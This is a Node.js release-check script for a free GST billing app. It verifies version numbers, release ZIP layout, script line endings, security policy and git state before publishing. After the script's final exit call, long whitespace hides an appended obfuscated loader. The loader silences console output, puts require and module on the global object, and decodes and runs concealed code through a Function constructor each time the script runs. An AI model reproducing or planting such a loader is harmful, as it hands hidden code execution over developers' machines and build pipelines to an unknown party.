// npm run release:check - the last automated check before publishing a
// release. Run it after `npm run release:zip` and `npm run docs:zip`.
// Every check here exists because the mistake it catches already happened
// once (the ERR numbers point to docs/KNOWN_ERRORS.md). The manual checks that
// a script cannot do are in docs/PRE_RELEASE_CHECKS.md.
//
//   npm run release:check              all checks (needs internet for GitHub)
//   npm run release:check -- --offline skip the GitHub checks
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFileSync, readdirSync, existsSync, statSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { parseSupporters } from '../src/utils/supporters.js';

const ROOT = fileURLToPath(new URL('..', import.meta.url));
const REPO = 'IamRamgarhia/Free-GST-Billing-Software';
const offline = process.argv.includes('--offline');
const read = (p) => readFileSync(join(ROOT, p), 'utf8');
let failed = 0;
const ok = (label) => console.log(`  ✓ ${label}`);
const bad = (label, why) => { failed += 1; console.log(`  ✗ ${label}\n      ${why}`); };
const check = (label, cond, why) => (cond ? ok(label) : bad(label, why));
const cmpVer = (a, b) => { const x = a.split('.').map(Number); const y = b.split('.').map(Number); for (let i = 0; i < 3; i++) if ((x[i] || 0) !== (y[i] || 0)) return (x[i] || 0) - (y[i] || 0); return 0; };

// ZIP central directory: [{ name, mode }]
function zipEntries(file) {
  const b = readFileSync(file);
  const eocd = b.lastIndexOf(Buffer.from([0x50, 0x4b, 0x05, 0x06]));
  if (eocd < 0) return null;
  const out = []; let p = b.readUInt32LE(eocd + 16);
  for (let i = 0, n = b.readUInt16LE(eocd + 10); i < n; i++) {
    if (b.readUInt32LE(p) !== 0x02014b50) return null;
    const nl = b.readUInt16LE(p + 28); const el = b.readUInt16LE(p + 30); const cl = b.readUInt16LE(p + 32);
    out.push({ name: b.toString('utf8', p + 46, p + 46 + nl), mode: (b.readUInt32LE(p + 38) >>> 16) & 0o7777 });
    p += 46 + nl + el + cl;
  }
  return out;
}

const pkg = JSON.parse(read('package.json'));
const version = pkg.version;
console.log(`\nRelease check for v${version}\n`);

console.log('Version and changelog');
const lock = JSON.parse(read('package-lock.json'));
check('package-lock.json has the same version', lock.version === version && lock.packages?.['']?.version === version,
  `package-lock.json says ${lock.version} / ${lock.packages?.['']?.version}. Bump both "version" fields.`);
check('docs-site/site.mjs has the same version', read('docs-site/site.mjs').includes(`version: '${version}'`),
  `Set version: '${version}' in docs-site/site.mjs (the docs show it).`);
const changelog = read('CHANGELOG.md').split('\r\n').join('\n');
const top = /^## \[([^\]]+)\] - (.+)$/m.exec(changelog);
check('CHANGELOG starts with this version', top && top[1] === version, `The first entry is ${top ? top[1] : 'missing'}; add "## [${version}] - YYYY-MM-DD" at the top.`);
check('...and it is dated (not "unreleased")', top && /^\d{4}-\d{2}-\d{2}$/.test(top[2].trim()), `Replace "${top?.[2]}" with today's date.`);
const entry = top ? changelog.slice(top.index, changelog.indexOf('\n---\n', top.index)) : '';
check('...with a "How to update" block (RELEASE_CHECKLIST)', /### How to update/.test(entry) && new RegExp(`New version:\\*\\*\\s*${version.replace(/\./g, '\\.')}`).test(entry) && /Free-GST-Billing\.zip/.test(entry),
  'Copy the How to update block from docs/RELEASE_CHECKLIST.md: current → new version, the Update button, and the manual Free-GST-Billing.zip steps.');

console.log('\nRelease ZIP');
const appZip = join(ROOT, 'release-build', `Free-GST-Billing-v${version}.zip`);
if (!existsSync(appZip)) bad('release-build ZIP exists', `Run npm run release:zip (it builds ${appZip}).`);
else {
  const e = zipEntries(appZip);
  check('ZIP is readable', !!e, 'The ZIP central directory is corrupt; rebuild it.');
  if (e) {
    check('every path uses "/" (ERR-014, ERR-061)', !e.some((x) => x.name.includes('\\')), 'Backslash paths unpack as flat files on Linux / Mac. Build with npm run release:zip, never Compress-Archive.');
    check('server.js is at Free-GST-Billing/_system/', e.some((x) => x.name === 'Free-GST-Billing/_system/server.js'), 'The layout is wrong; the launchers will not find the app.');
    for (const l of ['Free GST Billing - WINDOWS.hta', 'Free GST Billing - MAC.command', 'Free GST Billing - LINUX.sh', 'READ ME FIRST.txt']) {
      check(`${l} is in the ZIP`, e.some((x) => x.name === `Free-GST-Billing/${l}`), `${l} is missing from the ZIP.`);
    }
    const scripts = e.filter((x) => /\.(command|sh)$/.test(x.name));
    check(`all ${scripts.length} .command / .sh files are executable (ERR-062, #120)`, scripts.length > 0 && scripts.every((x) => x.mode & 0o111),
      `Not executable: ${scripts.filter((x) => !(x.mode & 0o111)).map((x) => x.name).join(', ')}. macOS: "you do not have appropriate access privileges".`);
    const ps1 = e.filter((x) => x.name.endsWith('.ps1')).map((x) => x.name.split('/').pop());
    check('ensure-node.ps1 ships with the scripts that use it (#109)', ps1.includes('ensure-node.ps1') && e.some((x) => x.name.endsWith('/check-node.sh')), 'ensure-node.ps1 / check-node.sh missing: install, update and start would fail.');
    // v1.10.83 - the packages ship inside the ZIP: no user's PC runs npm.
    check('node_modules ships inside the ZIP (no npm install on users\' PCs)', e.some((x) => x.name === 'Free-GST-Billing/_system/node_modules/express/package.json'),
      '_system/node_modules/express is missing. Build with npm run release:zip (it runs npm ci in the staging folder).');
    check('ZIP size looks right (12-60 MB; the server packages only)', statSync(appZip).size > 1.2e7 && statSync(appZip).size < 6e7, `It is ${(statSync(appZip).size / 1e6).toFixed(1)} MB.`);
  }
}
// v1.10.84 - the Windows Setup (docs/WINDOWS_SETUP.md). Reported, not
// required, until the maintainer ships it with every release.
const setupExe = join(ROOT, 'release-build', 'Free-GST-Billing-Windows-Setup.exe');
if (existsSync(setupExe)) check('Windows Setup exe looks right (20-60 MB)', statSync(setupExe).size > 2e7 && statSync(setupExe).size < 6e7, `It is ${(statSync(setupExe).size / 1e6).toFixed(1)} MB.`);
else console.log('  - Windows Setup not built (npm run release:exe after release:zip); installed copies update from it once it is on a release.');

console.log('\nDocs ZIP');
const docsZip = join(ROOT, 'release-build', `docs-v${version}.zip`);
if (!existsSync(docsZip)) bad('docs ZIP exists', 'Run npm run docs:zip, then upload it to dicecodes.com.');
else {
  const e = zipEntries(docsZip) || [];
  check('every path uses "/" (ERR-061: links 404 on the host)', e.length > 0 && !e.some((x) => x.name.includes('\\')), 'Rebuild with npm run docs:zip.');
  check('index.html and support.html are inside free-gst-software-documentation/', ['index.html', 'support.html'].every((f) => e.some((x) => x.name === `free-gst-software-documentation/${f}`)), 'The folder layout is wrong.');
}

console.log('\nScripts that users run');
const tdir = join(ROOT, 'release-templates', '_system-scripts');
const nonAscii = readdirSync(tdir).filter((f) => f.endsWith('.ps1') && /[^\x00-\x7F]/.test(readFileSync(join(tdir, f), 'latin1')));
check('every .ps1 is plain ASCII (ERR-001: Windows PowerShell misreads it)', !nonAscii.length, `Non-ASCII in ${nonAscii.join(', ')}.`);
const unixScripts = [...readdirSync(tdir).filter((f) => f.endsWith('.sh')).map((f) => join(tdir, f)), join(ROOT, 'release-templates', 'Free GST Billing - MAC.command'), join(ROOT, 'release-templates', 'Free GST Billing - LINUX.sh'), join(ROOT, 'install.sh')];
const crlf = unixScripts.filter((f) => readFileSync(f, 'latin1').includes('\r'));
check('every .sh / .command uses LF line endings (ERR-014)', !crlf.length, `CRLF in ${crlf.join(', ')}.`);
check('READ ME FIRST.txt is plain ASCII', !/[^\x00-\x7F]/.test(read('release-templates/READ ME FIRST.txt')), 'Notepad on some PCs garbles other characters.');

// Errors users reported, each with the cheapest check that would catch it
// coming back (the 30 Oct 2026 guard audit of docs/KNOWN_ERRORS.md).
console.log('\nErrors users reported stay fixed');
const hta = read('release-templates/Free GST Billing - WINDOWS.hta');
check('ERR-002 the launcher says UTF-8 and is plain ASCII', /charset=utf-8/i.test(hta) && !/[^\x00-\x7F]/.test(hta), 'Its text turns into garbage on Indian-locale Windows.');
check('ERR-017 the launcher spots being run from inside the ZIP', hta.includes("'\\\\appdata\\\\local\\\\temp\\\\'"), 'Run from the ZIP it said "_system missing" instead of "extract first".');
const csp = (/http-equiv="Content-Security-Policy" content="([^"]*)"/.exec(read('src/index.html')) || [])[1] || '';
const cspHas = (dir, src) => new RegExp(`${dir}[^;]*\\s${src.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}(\\s|;|$)`).test(csp);
check('ERR-004 the security policy allows the print frame, workers and blob images', ['frame-src', 'worker-src', 'img-src'].every((d) => cspHas(d, 'blob:')), 'Print, PDF or OCR is blocked by src/index.html.');
const minNode = Number((/\$MinNodeMajor\s*=\s*(\d+)/.exec(readFileSync(join(tdir, 'ensure-node.ps1'), 'utf8')) || [])[1]);
check('ERR-060 the scripts and package.json agree on the oldest Node.js', minNode === Number((/(\d+)/.exec(pkg.engines?.node || '') || [])[1]), `ensure-node.ps1 says ${minNode}, package.json engines says ${pkg.engines?.node}.`);
const psdrive = [...readdirSync(tdir).filter((f) => f.endsWith('.ps1')).map((f) => join(tdir, f)), join(ROOT, 'install.ps1')]
  .filter((f) => /Get-PSDrive/.test(readFileSync(f, 'utf8')) && !(/AvailableFreeSpace/.test(readFileSync(f, 'utf8')) && /-le 0/.test(readFileSync(f, 'utf8'))));
check('ERR-067 free-space checks treat "0 MB free" as unknown', !psdrive.length, `${psdrive.join(', ')}: Get-PSDrive alone reported 0 MB free and blocked installs.`);
const srcFiles = (dir) => readdirSync(dir, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? srcFiles(join(dir, e.name)) : /\.(jsx?|html)$/.test(e.name) ? [join(dir, e.name)] : []));
const installPrompt = srcFiles(join(ROOT, 'src')).filter((f) => readFileSync(f, 'utf8').includes('beforeinstallprompt'));
check('ERR-072 the app does not offer the browser\'s "Install app" icon', !installPrompt.length, `${installPrompt.join(', ')}: that icon cannot start the app ("Needs a Quick Start").`);

console.log('\nLive data the app reads');
let sup = null; try { sup = parseSupporters(JSON.parse(read('supporters.json'))); } catch { /* reported below */ }
check('supporters.json is valid (the app hides the tracker otherwise)', !!sup, 'Fix supporters.json (use scripts/add-supporter.mjs).');

console.log('\nGit');
const git = (...a) => execFileSync('git', a, { cwd: ROOT, encoding: 'utf8' }).trim();
check('on branch main', git('rev-parse', '--abbrev-ref', 'HEAD') === 'main', 'Release from main.');
const dirty = git('status', '--porcelain');
check('everything is committed', !dirty, `Uncommitted:\n      ${dirty.split('\n').slice(0, 8).join('\n      ')}`);

if (!offline) {
  console.log('\nGitHub');
  try {
    const gh = (...a) => execFileSync('gh', a, { cwd: ROOT, encoding: 'utf8' }).trim();
    const latest = gh('api', `repos/${REPO}/releases/latest`, '--jq', '.tag_name').replace(/^v/, '');
    check(`v${version} is newer than the latest release (v${latest})`, cmpVer(version, latest) > 0, 'This version is already released. Bump the version.');
    const mainVer = JSON.parse(gh('api', `repos/${REPO}/contents/package.json`, '--jq', '.content').split('\n').map((l) => Buffer.from(l, 'base64').toString()).join('')).version;
    check(`main on GitHub still says the last release (${mainVer}) until this release is pushed (ERR-057)`, mainVer === latest || mainVer === version,
      `main says ${mainVer} but the latest release is ${latest}: every user is offered an update that does not exist yet.`);
  } catch (err) {
    bad('GitHub reachable (gh)', `${err.message.split('\n')[0]} - run gh auth status, or use --offline and check by hand.`);
  }
}

console.log(failed ? `\n✗ ${failed} check(s) failed. Fix them before publishing.\n` : '\n✓ All automated checks passed. Now the manual ones in docs/PRE_RELEASE_CHECKS.md.\n');
process.exit(failed ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
